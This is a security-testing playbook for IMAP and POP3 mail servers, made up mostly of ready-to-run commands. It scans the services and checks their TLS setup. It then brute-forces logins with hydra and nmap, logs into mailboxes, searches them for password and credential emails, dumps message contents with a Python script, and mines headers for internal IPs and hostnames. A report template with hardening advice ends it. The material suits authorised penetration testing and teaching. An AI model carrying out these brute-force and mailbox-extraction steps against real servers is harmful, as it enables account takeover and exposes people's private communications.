# IMAP/POP3 Email Protocol Security Testing

## Overview
Complete security testing playbook for IMAP (143/993) and POP3 (110/995) email services.
Covers service detection, banner grabbing for version disclosure, STARTTLS security analysis,
credential brute-forcing, mailbox enumeration and content extraction, and email header analysis
to map internal infrastructure. Compromised mail servers provide access to sensitive
communications and often reveal internal network topology.

## Prerequisites
```bash
apt-get update && apt-get install -y nmap hydra openssl netcat-openbsd curl
pip install imaplib2
mkdir -p /workspace/output
export TARGET="10.10.10.70"
export DOMAIN="target.com"
```

---

## Phase 1: Service Detection & Port Scanning

```bash
# Scan IMAP and POP3 ports
nmap -sV -sC -p 110,143,993,995 $TARGET \
  -oN /workspace/output/${TARGET}_imap_pop3_nmap.txt

# Full version detection with scripts
nmap -p 110,143,993,995 --script imap-capabilities,pop3-capabilities,imap-ntlm-info,pop3-ntlm-info \
  $TARGET -oN /workspace/output/${TARGET}_mail_nse.txt

# Check for non-standard ports
nmap -sV -p 1143,2143,8143,1110,2110 --open $TARGET 2>/dev/null

# Quick connectivity test
echo "QUIT" | nc -w 5 $TARGET 143
echo "QUIT" | nc -w 5 $TARGET 110

# Test SSL/TLS ports
echo "QUIT" | openssl s_client -connect $TARGET:993 -quiet 2>/dev/null | head -3
echo "QUIT" | openssl s_client -connect $TARGET:995 -quiet 2>/dev/null | head -3

# Check MX records for mail server discovery
dig MX $DOMAIN +short | tee /workspace/output/${TARGET}_mx.txt
```

---

## Phase 2: Banner Grabbing & Version Fingerprinting

```bash
# IMAP banner grab (port 143)
echo "" | nc -w 5 $TARGET 143 2>&1 | head -3 \
  | tee /workspace/output/${TARGET}_imap_banner.txt

# POP3 banner grab (port 110)
echo "" | nc -w 5 $TARGET 110 2>&1 | head -3 \
  | tee /workspace/output/${TARGET}_pop3_banner.txt

# IMAP over TLS banner (port 993)
echo "" | openssl s_client -connect $TARGET:993 -quiet 2>/dev/null | head -3 \
  | tee /workspace/output/${TARGET}_imaps_banner.txt

# POP3 over TLS banner (port 995)
echo "" | openssl s_client -connect $TARGET:995 -quiet 2>/dev/null | head -3 \
  | tee /workspace/output/${TARGET}_pop3s_banner.txt

# IMAP CAPABILITY enumeration
(echo "a001 CAPABILITY"; sleep 2; echo "a002 LOGOUT") \
  | nc -w 5 $TARGET 143 | tee /workspace/output/${TARGET}_imap_caps.txt

# POP3 CAPA enumeration
(echo "CAPA"; sleep 2; echo "QUIT") \
  | nc -w 5 $TARGET 110 | tee /workspace/output/${TARGET}_pop3_caps.txt

# Check for NTLM info disclosure (Exchange/Dovecot)
nmap -p 143 --script imap-ntlm-info $TARGET
nmap -p 110 --script pop3-ntlm-info $TARGET

# Extract internal hostname from NTLM challenge
nmap -p 143 --script imap-ntlm-info $TARGET 2>/dev/null \
  | grep -i "dns\|netbios\|target" \
  | tee /workspace/output/${TARGET}_mail_ntlm.txt
```

---

## Phase 3: STARTTLS Security Testing

```bash
# Test IMAP STARTTLS support
(echo "a001 STARTTLS"; sleep 2; echo "a002 LOGOUT") \
  | nc -w 5 $TARGET 143

# Establish STARTTLS and check certificate on IMAP
openssl s_client -starttls imap -connect $TARGET:143 \
  -servername $DOMAIN 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -fingerprint \
  | tee /workspace/output/${TARGET}_imap_tls_cert.txt

# Test POP3 STARTTLS (STLS command)
(echo "STLS"; sleep 2; echo "QUIT") | nc -w 5 $TARGET 110

# Establish STARTTLS on POP3
openssl s_client -starttls pop3 -connect $TARGET:110 \
  -servername $DOMAIN 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates

# Enumerate TLS cipher suites on IMAP
nmap -p 143 --script ssl-enum-ciphers $TARGET \
  -oN /workspace/output/${TARGET}_imap_ciphers.txt

# Enumerate TLS cipher suites on IMAPS
nmap -p 993 --script ssl-enum-ciphers $TARGET \
  -oN /workspace/output/${TARGET}_imaps_ciphers.txt

# Check for weak SSL/TLS on POP3S
nmap -p 995 --script ssl-enum-ciphers $TARGET \
  -oN /workspace/output/${TARGET}_pop3s_ciphers.txt

# Test for SSLv3 / TLS 1.0 support (weak)
openssl s_client -connect $TARGET:993 -ssl3 2>&1 | grep "Protocol\|error"
openssl s_client -connect $TARGET:993 -tls1 2>&1 | grep "Protocol\|Cipher"
openssl s_client -connect $TARGET:995 -tls1 2>&1 | grep "Protocol\|Cipher"

# Check certificate validity
echo | openssl s_client -connect $TARGET:993 -servername $DOMAIN 2>/dev/null \
  | openssl x509 -noout -checkend 0 && echo "CERT VALID" || echo "CERT EXPIRED"

# Test for STARTTLS stripping vulnerability
# If plaintext commands work after STARTTLS advertised, stripping is possible
(echo "a001 CAPABILITY"; sleep 1; echo "a002 LOGIN test test"; sleep 1; echo "a003 LOGOUT") \
  | nc -w 5 $TARGET 143 2>&1 | grep -i "login\|plaintext\|ok"
```

---

## Phase 4: Credential Brute-Force

```bash
# Hydra IMAP brute-force (port 143)
hydra -L /usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt \
  -P /usr/share/wordlists/seclists/Passwords/Common-Credentials/best15.txt \
  $TARGET imap -s 143 -V -t 4 \
  -o /workspace/output/${TARGET}_imap_brute.txt

# Hydra IMAPS brute-force (port 993)
hydra -L /usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt \
  -P /usr/share/wordlists/seclists/Passwords/Common-Credentials/top-passwords-shortlist.txt \
  $TARGET imaps -s 993 -V -t 4 \
  -o /workspace/output/${TARGET}_imaps_brute.txt

# Hydra POP3 brute-force (port 110)
hydra -L /usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt \
  -P /usr/share/wordlists/seclists/Passwords/Common-Credentials/best15.txt \
  $TARGET pop3 -s 110 -V -t 4 \
  -o /workspace/output/${TARGET}_pop3_brute.txt

# Hydra POP3S brute-force (port 995)
hydra -L users.txt -P passwords.txt \
  $TARGET pop3s -s 995 -V -t 4 \
  -o /workspace/output/${TARGET}_pop3s_brute.txt

# Nmap brute-force scripts
nmap -p 143 --script imap-brute $TARGET \
  -oN /workspace/output/${TARGET}_imap_nmap_brute.txt
nmap -p 110 --script pop3-brute $TARGET \
  -oN /workspace/output/${TARGET}_pop3_nmap_brute.txt

# Test with domain prefix formats
hydra -L users.txt -P passwords.txt \
  $TARGET imap -s 143 -V -t 4 \
  -m "LOGIN" -e nsr

# Manual IMAP login test
(echo "a001 LOGIN admin password123"; sleep 2; echo "a002 LOGOUT") \
  | nc -w 5 $TARGET 143

# Manual POP3 login test
(echo "USER admin"; sleep 1; echo "PASS password123"; sleep 1; echo "QUIT") \
  | nc -w 5 $TARGET 110
```

---

## Phase 5: Mailbox Enumeration & Content Extraction

```bash
# IMAP: List all mailboxes after authentication
(echo 'a001 LOGIN user@domain.com password123'; sleep 1;
 echo 'a002 LIST "" "*"'; sleep 2;
 echo 'a003 LOGOUT') | openssl s_client -connect $TARGET:993 -quiet 2>/dev/null \
  | tee /workspace/output/${TARGET}_imap_mailboxes.txt

# IMAP: Examine INBOX
(echo 'a001 LOGIN user@domain.com password123'; sleep 1;
 echo 'a002 SELECT INBOX'; sleep 1;
 echo 'a003 SEARCH ALL'; sleep 1;
 echo 'a004 LOGOUT') | openssl s_client -connect $TARGET:993 -quiet 2>/dev/null \
  | tee /workspace/output/${TARGET}_imap_inbox.txt

# IMAP: Fetch email headers (first 10 messages)
(echo 'a001 LOGIN user@domain.com password123'; sleep 1;
 echo 'a002 SELECT INBOX'; sleep 1;
 echo 'a003 FETCH 1:10 (BODY[HEADER])'; sleep 3;
 echo 'a004 LOGOUT') | openssl s_client -connect $TARGET:993 -quiet 2>/dev/null \
  | tee /workspace/output/${TARGET}_imap_headers.txt

# IMAP: Search for emails with attachments
(echo 'a001 LOGIN user@domain.com password123'; sleep 1;
 echo 'a002 SELECT INBOX'; sleep 1;
 echo 'a003 SEARCH HEADER Content-Type multipart/mixed'; sleep 2;
 echo 'a004 LOGOUT') | openssl s_client -connect $TARGET:993 -quiet 2>/dev/null

# IMAP: Search for password-related emails
(echo 'a001 LOGIN user@domain.com password123'; sleep 1;
 echo 'a002 SELECT INBOX'; sleep 1;
 echo 'a003 SEARCH BODY "password"'; sleep 2;
 echo 'a004 SEARCH SUBJECT "password"'; sleep 2;
 echo 'a005 SEARCH SUBJECT "credentials"'; sleep 2;
 echo 'a006 LOGOUT') | openssl s_client -connect $TARGET:993 -quiet 2>/dev/null \
  | tee /workspace/output/${TARGET}_imap_password_search.txt

# POP3: List and retrieve messages
(echo "USER user@domain.com"; sleep 1;
 echo "PASS password123"; sleep 1;
 echo "STAT"; sleep 1;
 echo "LIST"; sleep 1;
 echo "RETR 1"; sleep 2;
 echo "QUIT") | openssl s_client -connect $TARGET:995 -quiet 2>/dev/null \
  | tee /workspace/output/${TARGET}_pop3_messages.txt

# Python IMAP full mailbox dump
python3 -c "
import imaplib
import email
import os

imap = imaplib.IMAP4_SSL('$TARGET', 993)
imap.login('user@domain.com', 'password123')
imap.select('INBOX')
_, msg_nums = imap.search(None, 'ALL')
for num in msg_nums[0].split()[:20]:
    _, data = imap.fetch(num, '(RFC822)')
    msg = email.message_from_bytes(data[0][1])
    print(f'From: {msg[\"From\"]}')
    print(f'To: {msg[\"To\"]}')
    print(f'Subject: {msg[\"Subject\"]}')
    print('---')
imap.logout()
" 2>/dev/null | tee /workspace/output/${TARGET}_imap_dump.txt
```

---

## Phase 6: Email Header Analysis for Infrastructure Mapping

```bash
# Extract Received headers to map internal infrastructure
grep -i "^Received:" /workspace/output/${TARGET}_imap_headers.txt \
  | tee /workspace/output/${TARGET}_mail_received_headers.txt

# Parse internal IPs from Received headers
grep -oE '([0-9]{1,3}\.){3}[0-9]{1,3}' /workspace/output/${TARGET}_mail_received_headers.txt \
  | sort -u | tee /workspace/output/${TARGET}_mail_internal_ips.txt

# Extract internal hostnames from headers
grep -oE '[a-zA-Z0-9._-]+\.(internal|local|corp|intranet|private)' \
  /workspace/output/${TARGET}_imap_headers.txt \
  | sort -u | tee /workspace/output/${TARGET}_mail_internal_hosts.txt

# Extract X-Originating-IP headers
grep -i "X-Originating-IP" /workspace/output/${TARGET}_imap_headers.txt \
  | tee /workspace/output/${TARGET}_mail_originating_ips.txt

# Map mail routing path
grep -i "Received:\|X-Received:\|X-MS-Exchange\|X-OriginatorOrg" \
  /workspace/output/${TARGET}_imap_headers.txt \
  | tee /workspace/output/${TARGET}_mail_routing.txt

# Extract email software versions from headers
grep -iE "X-Mailer:|User-Agent:|X-MimeOLE:|X-MS-Exchange" \
  /workspace/output/${TARGET}_imap_headers.txt \
  | sort -u | tee /workspace/output/${TARGET}_mail_software.txt

# Extract all email addresses (internal contacts)
grep -oE '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' \
  /workspace/output/${TARGET}_imap_headers.txt \
  | sort -u | tee /workspace/output/${TARGET}_mail_addresses.txt

# Detect mail server software from headers
grep -i "Microsoft\|Postfix\|Dovecot\|Exim\|Sendmail\|Zimbra\|hMailServer" \
  /workspace/output/${TARGET}_imap_headers.txt | sort -u

# Check for internal relay information
grep -i "relay\|gateway\|smarthost\|outbound" \
  /workspace/output/${TARGET}_imap_headers.txt

# Authentication-Results header (SPF/DKIM/DMARC status)
grep -i "Authentication-Results" /workspace/output/${TARGET}_imap_headers.txt \
  | tee /workspace/output/${TARGET}_mail_auth_results.txt

# Comprehensive header analysis script
python3 -c "
import re
import sys

headers_file = '/workspace/output/${TARGET}_imap_headers.txt'
try:
    with open(headers_file) as f:
        content = f.read()
except FileNotFoundError:
    print('No headers file found')
    sys.exit(0)

print('=== Internal IPs ===')
ips = set(re.findall(r'(?:10\.\d+\.\d+\.\d+|172\.(?:1[6-9]|2\d|3[01])\.\d+\.\d+|192\.168\.\d+\.\d+)', content))
for ip in sorted(ips):
    print(f'  {ip}')

print('\n=== Internal Hostnames ===')
hosts = set(re.findall(r'[a-zA-Z0-9.-]+\.(?:internal|local|corp|intranet)', content, re.I))
for h in sorted(hosts):
    print(f'  {h}')

print('\n=== Mail Servers in Path ===')
servers = set(re.findall(r'from\s+([a-zA-Z0-9.-]+)\s', content, re.I))
for s in sorted(servers):
    print(f'  {s}')

print('\n=== Software Detected ===')
for pattern in ['Postfix', 'Dovecot', 'Exchange', 'Exim', 'Sendmail', 'Zimbra']:
    if re.search(pattern, content, re.I):
        print(f'  {pattern}')
" | tee /workspace/output/${TARGET}_mail_infra_analysis.txt
```

---

## Report Template

```
# IMAP/POP3 Security Assessment Report — [TARGET]
Date: [DATE]
Tester: [NAME]

## Executive Summary
[Assessment of email protocol security posture]

## Findings

### 1. Service Detection
- IMAP (143): [OPEN/CLOSED]
- IMAPS (993): [OPEN/CLOSED]
- POP3 (110): [OPEN/CLOSED]
- POP3S (995): [OPEN/CLOSED]
- Software: [Dovecot/Exchange/Zimbra/etc.]
- Version: [version if disclosed]

### 2. TLS/STARTTLS Configuration
- STARTTLS supported: [IMAP: YES/NO, POP3: YES/NO]
- Weak protocols: [SSLv3/TLS1.0 enabled]
- Weak ciphers: [list]
- Certificate: [VALID/EXPIRED/SELF-SIGNED]

### 3. Authentication
- Weak credentials found: [count]
- Auth methods: [LOGIN/PLAIN/CRAM-MD5/NTLM]
- NTLM info leak: [internal domain/hostname]

### 4. Mailbox Analysis
- Mailboxes accessible: [count]
- Emails containing credentials: [count]
- Sensitive attachments: [count]

### 5. Infrastructure Mapping
- Internal IPs discovered: [list]
- Internal hostnames: [list]
- Mail routing path: [diagram]
- Software versions: [list]

## Risk Rating: [CRITICAL/HIGH/MEDIUM/LOW]

## Recommendations
1. Enforce TLS 1.2+ and disable SSLv3/TLS 1.0
2. Require STARTTLS before authentication (disable plaintext LOGIN)
3. Implement account lockout policies for brute-force protection
4. Strip internal headers (Received, X-Originating-IP) from outbound mail
5. Deploy multi-factor authentication for email access
6. Use IMAPS (993) and POP3S (995) exclusively; disable plaintext ports
7. Monitor for brute-force attempts in mail server logs
8. Remove or sanitize banners that disclose software versions
```

---

## Pro Tips

1. **NTLM info on IMAP/POP3** reveals internal domain name and hostname — use `imap-ntlm-info` nmap script
2. **Received headers** in emails expose the entire internal mail routing path including private IPs
3. **IMAP SEARCH** supports powerful queries — search for "password", "credential", "vpn" in subject/body
4. **POP3 is stateless** — each connection starts fresh; IMAP maintains state and is richer for enumeration
5. **X-Originating-IP** header reveals the sender's actual IP address — useful for mapping internal users
6. **Zimbra/Exchange** often have web interfaces on the same server — check ports 443/8443 for webmail

## Summary

IMAP/POP3 testing flow: scan ports 110/143/993/995 → banner grab for version disclosure → enumerate capabilities and NTLM info → test STARTTLS and TLS configuration → brute-force credentials with hydra → enumerate mailboxes and search for sensitive content → extract email headers → analyze Received headers for internal IPs and hostnames → map mail routing infrastructure → check for credential leaks in email bodies.
